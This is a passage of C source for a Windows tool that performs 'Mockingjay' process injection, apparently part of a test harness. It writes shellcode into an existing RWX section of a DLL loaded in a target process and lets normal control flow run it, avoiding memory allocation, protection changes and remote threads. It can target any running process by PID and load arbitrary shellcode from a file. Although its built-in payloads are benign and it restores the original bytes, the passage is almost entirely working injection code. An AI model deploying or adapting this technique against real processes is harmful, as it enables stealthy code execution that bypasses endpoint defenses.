                                    uint64_t addr, SIZE_T size)
{
    uint64_t cur = addr;
    uint64_t end = addr + (uint64_t)size;

    if (end < addr) {
        return 0;
    }
    while (cur < end) {
        MEMORY_BASIC_INFORMATION mbi;
        DWORD prot;
        DWORD base_prot;
        uint64_t region_end;

        if (VirtualQueryEx(h_proc, (LPCVOID)(uintptr_t)cur, &mbi,
                           sizeof(mbi)) != sizeof(mbi)) {
            fprintf(stderr, "[-] VirtualQueryEx(0x%llx) failed (error %lu)\n",
                    (unsigned long long)cur, GetLastError());
            return 0;
        }
        if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE ||
            (uint64_t)(uintptr_t)mbi.AllocationBase != module_base) {
            fprintf(stderr, "[-] target range 0x%llx is not committed MEM_IMAGE "
                            "owned by host module (state=0x%lx type=0x%lx base=0x%llx)\n",
                    (unsigned long long)cur, (unsigned long)mbi.State,
                    (unsigned long)mbi.Type,
                    (unsigned long long)(uintptr_t)mbi.AllocationBase);
            return 0;
        }
        prot = mbi.Protect;
        base_prot = prot & 0xFFU;
        /* An RWX PE section is often mapped as PAGE_EXECUTE_WRITECOPY by the
         * image loader; writing it via WriteProcessMemory breaks copy-on-write
         * without any VirtualProtectEx call.  Already-dirtied pages show up as
         * PAGE_EXECUTE_READWRITE. */
        if ((prot & (PAGE_GUARD | PAGE_NOACCESS)) ||
            (base_prot != PAGE_EXECUTE_READWRITE &&
             base_prot != PAGE_EXECUTE_WRITECOPY)) {
            fprintf(stderr, "[-] target range 0x%llx is not existing RWX memory "
                            "(protect=0x%lx; expected PAGE_EXECUTE_READWRITE or "
                            "PAGE_EXECUTE_WRITECOPY)\n",
                    (unsigned long long)cur, (unsigned long)prot);
            return 0;
        }
        region_end = (uint64_t)(uintptr_t)mbi.BaseAddress + mbi.RegionSize;
        if (region_end <= cur) {
            return 0;
        }
        cur = region_end;
    }
    return 1;
}

static int resolve_target_location(HANDLE h_proc, const ModuleInfo *mod,
                                   const RemotePeInfo *pe,
                                   const char *section_name,
                                   const char *function_name,
                                   int has_offset, DWORD rwx_offset,
                                   DWORD total_len, TargetLocation *out)
{
    SIZE_T i;
    int saw_rwx = 0;
    int saw_section = 0;
    int saw_trigger = 0;

    ZeroMemory(out, sizeof(*out));

    for (i = 0; i < (SIZE_T)pe->section_count; i++) {
        const PeSection *sec = &pe->sections[i];
        DWORD offset = 0;
        const char *source = NULL;
        uint64_t patch_rva;
        uint64_t patch_addr;

        if (!section_is_rwx(sec)) {
            continue;
        }
        saw_rwx = 1;
        if (section_name && section_name[0] != 0 &&
            strcmp(sec->name, section_name) != 0) {
            continue;
        }
        saw_section = 1;
        if (sec->vsize == 0 || sec->vsize > MAX_SECTION_SCAN) {
            continue;
        }

        if (has_offset) {
            offset = rwx_offset;
            source = "--rwx-offset";
            if ((uint64_t)offset + total_len > sec->vsize) {
                continue;
            }
            saw_trigger = 1;
        } else {
            BYTE *buf;
            if (function_name == NULL || function_name[0] == '\0') {
                continue;
            }
            if (sec->rva >= mod->size ||
                sec->vsize > mod->size - sec->rva) {
                continue;
            }
            buf = (BYTE *)malloc((size_t)sec->vsize);
            if (!buf) {
                fprintf(stderr, "[-] out of memory reading RWX section %s\n",
                        sec->name);
                return 0;
            }
            if (!read_remote(h_proc, mod->base + sec->rva, buf,
                             (SIZE_T)sec->vsize)) {
                fprintf(stderr, "[-] ReadProcessMemory(RWX section %s) failed "
                                "(error %lu)\n", sec->name, GetLastError());
                free(buf);
                continue;
            }
            if (!find_autoload_stub(buf, (SIZE_T)sec->vsize,
                                    function_name, &offset)) {
                free(buf);
                continue;
            }
            free(buf);
            source = "msys autoload stub";
            if ((uint64_t)offset + total_len > sec->vsize) {
                fprintf(stderr, "[-] trigger stub %s at %s+0x%lx is too close "
                                "to section end for %lu wrapper bytes\n",
                        function_name, sec->name, (unsigned long)offset,
                        (unsigned long)total_len);
                saw_trigger = 1;
                continue;
            }
            saw_trigger = 1;
        }

        patch_rva = sec->rva + (uint64_t)offset;
        patch_addr = mod->base + patch_rva;
        if (patch_rva + (uint64_t)total_len > mod->size) {
            fprintf(stderr, "[-] selected trigger range is outside module bounds\n");
            continue;
        }
        if (!validate_rwx_image_range(h_proc, mod->base, patch_addr, total_len)) {
            continue;
        }

        out->sec = *sec;
        out->section_offset = offset;
        out->patch_rva = patch_rva;
        out->patch_addr = patch_addr;
        out->source = source;
        return 1;
    }

    if (!saw_rwx) {
        fprintf(stderr, "[-] loaded module has no PE section with RWX "
                        "characteristics; precondition missing\n");
    } else if (!saw_section) {
        fprintf(stderr, "[-] requested RWX section %s was not found in the "
                        "loaded module\n", section_name ? section_name : "");
    } else if (!has_offset && !saw_trigger) {
        fprintf(stderr, "[-] no msys autoload stub named '%s' was found in an "
                        "RWX section; use --rwx-offset or the correct --function\n",
                function_name ? function_name : "");
    } else {
        fprintf(stderr, "[-] no suitable RWX trigger range of %lu bytes could "
                        "be validated\n", (unsigned long)total_len);
    }
    return 0;
}

static int restore_original_bytes(HANDLE h_proc, uint64_t addr,
                                  const BYTE *backup, DWORD size,
                                  BYTE *verify)
{
    if (!write_remote_split(h_proc, addr, backup, size)) {
        fprintf(stderr, "[-] WriteProcessMemory(restore RWX bytes) failed "
                        "(error %lu)\n", GetLastError());
        return 0;
    }
    FlushInstructionCache(h_proc, (LPCVOID)(uintptr_t)addr, size);
    if (!read_remote(h_proc, addr, verify, size) ||
        memcmp(verify, backup, size) != 0) {
        fprintf(stderr, "[-] restored RWX bytes failed read-back verification\n");
        return 0;
    }
    return 1;
}

static int build_temp_marker_path(DWORD pid, WCHAR *path, size_t path_chars)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH + 1, temp_dir);
    if (n == 0 || n > MAX_PATH) {
        return 0;
    }
    if (swprintf(path, path_chars, L"%ls%lu.txt", temp_dir,
                 (unsigned long)pid) < 0) {
        return 0;
    }
    return 1;
}

int main(int argc, char **argv)
{
    DWORD target_pid = 0;
    DWORD victim_wait = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    const char *victim_mode_name = "msys";
    const WCHAR *host_dll = DEFAULT_HOST_DLL;
    int host_dll_owned = 0;
    int host_dll_is_default = 1;
    int force_fixture = 0;
    WCHAR fixture_path[MAX_PATH + 1];
    int fixture_created = 0;
    const char *section_name = NULL;
    const char *function_name = DEFAULT_FUNCTION;
    int has_offset = 0;
    DWORD rwx_offset = 0;
    int keep_victim = 0;
    int victim_mode = 0;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;
    HANDLE h_proc = NULL;
    ModuleInfo mod;
    RemotePeInfo pe;
    TargetLocation target;
    WrapperLayout layout;
    BYTE *wrapper = NULL;
    BYTE *backup = NULL;
    BYTE *verify = NULL;
    uint64_t counter_addr = 0;
    int patched = 0;
    int leave_patched = 0;
    int process_exited = 0;
    DWORD process_code = 0;
    int rc = 1;
    int i;

    ZeroMemory(&pi, sizeof(pi));
    fixture_path[0] = 0;
    ZeroMemory(&mod, sizeof(mod));
    ZeroMemory(&pe, sizeof(pe));
    ZeroMemory(&target, sizeof(target));
    ZeroMemory(&layout, sizeof(layout));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            victim_mode_name = argv[++i];
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--dll") == 0 && i + 1 < argc) {
            const char *name = argv[++i];
            size_t len = strlen(name) + 1;
            WCHAR *wide = (WCHAR *)malloc(len * sizeof(WCHAR));
            if (!wide) {
                fprintf(stderr, "[-] out of memory for --dll\n");
                return 1;
            }
            if (MultiByteToWideChar(CP_ACP, 0, name, -1, wide, (int)len) == 0) {
                fprintf(stderr, "[-] invalid --dll name '%s'\n", name);
                free(wide);
                return 2;
            }
            host_dll = wide;
            host_dll_owned = 1;
            host_dll_is_default = 0;
        } else if (strcmp(argv[i], "--section") == 0 && i + 1 < argc) {
            section_name = argv[++i];
        } else if (strcmp(argv[i], "--function") == 0 && i + 1 < argc) {
            function_name = argv[++i];
        } else if (strcmp(argv[i], "--rwx-offset") == 0 && i + 1 < argc) {
            char *endp = NULL;
            unsigned long v = strtoul(argv[++i], &endp, 0);
            if (!endp || *endp != '\0' || v > 0xFFFFFFFFUL) {
                fprintf(stderr, "[-] invalid --rwx-offset '%s'\n", argv[i]);
                return 2;
            }
            rwx_offset = (DWORD)v;
            has_offset = 1;
        } else if (strcmp(argv[i], "--fixture-dll") == 0) {
            force_fixture = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode) {
        if (strcmp(victim_mode_name, "msys") != 0) {
            fprintf(stderr, "[-] unsupported victim mode '%s' (only 'msys' is implemented)\n",
                    victim_mode_name);
            return 2;
        }
        return run_victim(victim_wait, host_dll, section_name, function_name,
                          has_offset, rwx_offset);
    }

    setvbuf(stdout, NULL, _IONBF, 0);

    if (shellcode_path == NULL && strcmp(payload_name, "exit_error") == 0 &&
        target_pid != 0) {
        fprintf(stderr, "[-] refusing --payload exit_error with --pid: "
                        "exit_error is only allowed on a self-spawned victim\n");
        return 2;
    }

    if (target_pid == 0 && host_dll_is_default &&
        (force_fixture || !default_msys_available())) {
        if (!extract_fixture_dll(fixture_path, sizeof(fixture_path) / sizeof(fixture_path[0]))) {
            fprintf(stderr, "[-] msys-2.0.dll is not installed and the embedded "
                            "RWX-section fixture DLL could not be extracted\n");
            goto cleanup;
        }
        fixture_created = 1;
        host_dll = fixture_path;
        printf("[*] using embedded RWX-section fixture DLL\n");
        printf("[+] fixture DLL extracted to %ls\n", fixture_path);
    }

    printf("[*] Technique 19: Mockingjay (remote RWX-section shellcode)\n");
    printf("[*] required precondition: target already loads a DLL with an existing "
           "RWX section (lab victim --victim-mode msys loads %ls and exercises the "
           "selected stub)\n", wcs_basename(host_dll));

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' "
                            "(try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    if (!sc || sc_size == 0) {
        fprintf(stderr, "[-] no payload resolved\n");
        goto cleanup;
    }
    if (!compute_wrapper_layout(sc_size, &layout)) {
        fprintf(stderr, "[-] payload too large for wrapper layout\n");
        goto cleanup;
    }
    printf("[+] payload: %s (%lu bytes), wrapper layout %lu bytes total\n",
           sc_source, (unsigned long)sc_size, (unsigned long)layout.total);

    /* Obtain target and ensure the RWX-section DLL is loaded. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, host_dll, section_name, function_name,
                          has_offset, rwx_offset, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu\n", (unsigned long)target_pid);
        printf("[*] lab victim precondition: --victim-mode msys loads %ls and "
               "exercises the selected RWX stub once patched (test harness only)\n",
               host_dll);
        if (!wait_for_victim_ready(target_pid, pi.hProcess, MODULE_WAIT_MS)) {
            fprintf(stderr, "[-] spawned victim did not signal DLL/trigger ready "
                            "within %lu ms\n", (unsigned long)MODULE_WAIT_MS);
            goto cleanup;
        }
        if (!wait_for_module(target_pid, pi.hProcess, host_dll, &mod, MODULE_WAIT_MS)) {
            fprintf(stderr, "[-] host DLL %ls was not loaded by spawned victim "
                            "within %lu ms\n", host_dll,
                    (unsigned long)MODULE_WAIT_MS);
            fprintf(stderr, "[-] precondition missing: victim must be able to load "
                            "the chosen DLL\n");
            goto cleanup;
        }
    } else {
        printf("[+] target pid: %lu (existing process)\n", (unsigned long)target_pid);
        if (!find_module(target_pid, host_dll, &mod)) {
            fprintf(stderr, "[-] target pid %lu does not have host DLL %ls loaded\n",
                    (unsigned long)target_pid, host_dll);
            fprintf(stderr, "[-] precondition missing: target must already have a "
                            "DLL with an existing RWX section loaded\n");
            goto cleanup;
        }
    }
    printf("[+] host module %ls base=0x%llx size=0x%llx path=%ls\n",
           wcs_basename(host_dll),
           (unsigned long long)mod.base,
           (unsigned long long)mod.size,
           mod.path);

    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION |
                         SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (VM_OPERATION | VM_WRITE | VM_READ | "
           "QUERY_INFORMATION | SYNCHRONIZE; no PROCESS_CREATE_THREAD)\n");

    if (!parse_remote_pe(h_proc, mod.base, &pe)) {
        goto cleanup;
    }
    if (!resolve_target_location(h_proc, &mod, &pe, section_name, function_name,
                                 has_offset, rwx_offset, layout.total, &target)) {
        fprintf(stderr, "[-] precondition missing: could not locate and validate "
                        "an existing RWX section/trigger range in %ls\n",
                wcs_basename(host_dll));
        goto cleanup;
    }
    counter_addr = target.patch_addr + layout.counter_off;
    printf("[+] RWX section %s rva=0x%llx vsize=0x%llx characteristics=0x%lx "
           "(existing RWX PE section; executable+writable/COW MEM_IMAGE)\n",
           target.sec.name,
           (unsigned long long)target.sec.rva,
           (unsigned long long)target.sec.vsize,
           (unsigned long)target.sec.characteristics);
    printf("[+] trigger at section+0x%lx rva=0x%llx addr=0x%llx (%s%s%s)\n",
           (unsigned long)target.section_offset,
           (unsigned long long)target.patch_rva,
           (unsigned long long)target.patch_addr,
           target.source ? target.source : "unknown",
           (!has_offset && function_name) ? " " : "",
           (!has_offset && function_name) ? function_name : "");
    printf("[+] completion counter @ 0x%llx, return trampoline @ +0x%lx\n",
           (unsigned long long)counter_addr,
           (unsigned long)layout.completion_off);
    printf("[*] writing directly into existing RWX memory: no VirtualAllocEx, "
           "no VirtualProtectEx, no remote thread/APC\n");

    /* Clear the expected marker file before patching so side-effect
     * verification cannot be satisfied by a stale file from an earlier run. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR marker[MAX_PATH + 64];
        if (build_temp_marker_path(target_pid, marker,
                                   sizeof(marker) / sizeof(marker[0]))) {
            if (DeleteFileW(marker)) {
                printf("[*] removed pre-existing temp marker %ls\n", marker);
            }
        }
    }

    backup = (BYTE *)malloc(layout.total);
    verify = (BYTE *)malloc(layout.total);
    wrapper = (BYTE *)malloc(layout.total);
    if (!backup || !verify || !wrapper) {
        fprintf(stderr, "[-] out of memory for RWX backup/wrapper buffers\n");
        goto cleanup;
    }
    if (!read_remote(h_proc, target.patch_addr, backup, layout.total)) {
        fprintf(stderr, "[-] ReadProcessMemory(RWX backup) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    printf("[+] backed up %lu original RWX-section bytes\n",
           (unsigned long)layout.total);

    build_wrapper(wrapper, &layout, sc, sc_size);
    /* Mark patched before the split write: if the second write fails the first
     * part was already written and cleanup must restore the backup bytes. */
    patched = 1;
    if (!write_remote_split(h_proc, target.patch_addr, wrapper, layout.total)) {
        fprintf(stderr, "[-] WriteProcessMemory(RWX wrapper+shellcode) failed "
                        "(error %lu)\n", GetLastError());
        goto cleanup;
    }
    FlushInstructionCache(h_proc, (LPCVOID)(uintptr_t)target.patch_addr,
                          layout.total);
    if (!read_remote(h_proc, target.patch_addr, verify, layout.total) ||
        memcmp(verify, wrapper, layout.total) != 0) {
        fprintf(stderr, "[-] RWX wrapper+shellcode read-back verification failed\n");
        goto cleanup;
    }
    printf("[+] wrote and verified %lu bytes in existing RWX section; waiting for "
           "normal control flow to reach the trigger stub...\n",
           (unsigned long)layout.total);

    /* Wait for the completion marker (written by the return trampoline) or
     * target exit (e.g. exit_error payload). */
    {
        ULONGLONG wait_start = GetTickCount64();
        int completed = 0;
        int timed_out = 0;
        uint64_t counter = 0;

        for (;;) {
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                break;
            }
            counter = 0;
            if (read_remote(h_proc, counter_addr, &counter, sizeof(counter)) &&
                counter != 0) {
                completed = 1;
                break;
            }
            if ((DWORD)(GetTickCount64() - wait_start) >= timeout_ms) {
                timed_out = 1;
                break;
            }
            Sleep(POLL_MS);
        }

        if (process_exited) {
            if (result_check && strcmp(result_check, "exit_error") == 0) {
                if (process_code != 42) {
                    fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                            (unsigned long)process_code);
                    patched = 0; /* process is gone */
                    goto cleanup;
                }
                patched = 0; /* process is gone; nothing left to restore */
                printf("[+] target exited with code 42; verified exit_error payload "
                       "ran via normal control flow (no restore possible)\n");
                rc = 0;
            } else if (result_check == NULL) {
                patched = 0; /* process is gone */
                printf("[+] custom shellcode caused target exit (exit code=%lu); "
                       "restoration not possible\n",
                       (unsigned long)process_code);
                rc = 0;
            } else {
                fprintf(stderr, "[-] target exited unexpectedly during %s payload "
                                "(exit code=%lu)\n",
                        result_check, (unsigned long)process_code);
                patched = 0; /* process is gone */
                goto cleanup;
            }
        } else if (timed_out) {
            fprintf(stderr, "[-] normal-flow trigger did not complete the payload "
                            "within %lu ms; leaving %lu overwritten bytes at 0x%llx "
                            "in live target (no remote thread created)\n",
                    (unsigned long)timeout_ms, (unsigned long)layout.total,
                    (unsigned long long)target.patch_addr);
            leave_patched = 1;
            goto cleanup;
        } else if (completed) {
            printf("[+] completion marker incremented (value=%llu) at 0x%llx: "
                   "payload executed and returned via normal control flow\n",
                   (unsigned long long)counter,
                   (unsigned long long)counter_addr);

            /* The completion trampoline increments the counter and then jumps
             * via the save slot inside the patched range. Give the triggering
             * thread time to leave the completion trampoline before restoring
             * the original bytes over it. */
            Sleep(SETTLE_MS);

            if (!restore_original_bytes(h_proc, target.patch_addr, backup,
                                        layout.total, verify)) {
                leave_patched = 1;
                goto cleanup;
            }
            patched = 0;
            printf("[+] restored %lu original RWX-section bytes (read-back "
                   "verified; protection was never changed)\n",
                   (unsigned long)layout.total);

            if (result_check && strcmp(result_check, "create_temp_file") == 0) {
                WCHAR marker[MAX_PATH + 64];
                if (!build_temp_marker_path(target_pid, marker,
                                            sizeof(marker) / sizeof(marker[0]))) {
                    fprintf(stderr, "[-] GetTempPathW failed for verification\n");
                    goto cleanup;
                }
                if (GetFileAttributesW(marker) != INVALID_FILE_ATTRIBUTES) {
                    wprintf(L"[+] verified temp file created: %ls\n", marker);
                } else {
                    fprintf(stderr, "[-] expected temp file not found: %ls\n",
                            marker);
                    goto cleanup;
                }
            } else if (result_check && strcmp(result_check, "exit_error") == 0) {
                fprintf(stderr, "[-] exit_error payload returned instead of "
                                "terminating the target unexpectedly\n");
                goto cleanup;
            } else if (result_check && strcmp(result_check, "print_message") == 0) {
                printf("[+] print_message payload completed; expected MutaGen-ICE "
                       "on inherited stdout%s\n",
                       spawned ? "" : " (not programmatically checked for --pid)");
            } else {
                printf("[+] custom shellcode completed and returned\n");
            }

            Sleep(SETTLE_MS);
            if (WaitForSingleObject(h_proc, 100) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target exited unexpectedly during stability "
                                "check, exit code=%lu\n",
                        (unsigned long)process_code);
                goto cleanup;
            }
            printf("[+] target process still running and stable\n");
            rc = 0;
        }
    }

cleanup:
    if (patched && !leave_patched && !process_exited && h_proc && backup) {
        if (restore_original_bytes(h_proc, target.patch_addr, backup,
                                   layout.total, verify)) {
            patched = 0;
            printf("[+] restored original RWX-section bytes during cleanup\n");
        } else {
            fprintf(stderr, "[-] cleanup could not restore RWX-section bytes\n");
        }
    }
    if (leave_patched && !process_exited) {
        printf("[*] leaving %lu overwritten bytes at 0x%llx in live target\n",
               (unsigned long)layout.total,
               (unsigned long long)target.patch_addr);
    }

    if (wrapper) {
        free(wrapper);
    }
    if (backup) {
        free(backup);
    }
    if (verify) {
        free(verify);
    }
    if (h_proc) {
        CloseHandle(h_proc);
    }

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            TerminateProcess(pi.hProcess, 0);
            WaitForSingleObject(pi.hProcess, 1000);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (fixture_created) {
        if (!DeleteFileW(fixture_path)) {
            fprintf(stderr, "[-] could not delete temporary fixture DLL %ls "
                            "(error %lu)\n", fixture_path, GetLastError());
        }
    }

    if (sc_owned) {
        free((void *)sc);
    }
    if (host_dll_owned) {
        free((void *)host_dll);
    }

    return rc;
}
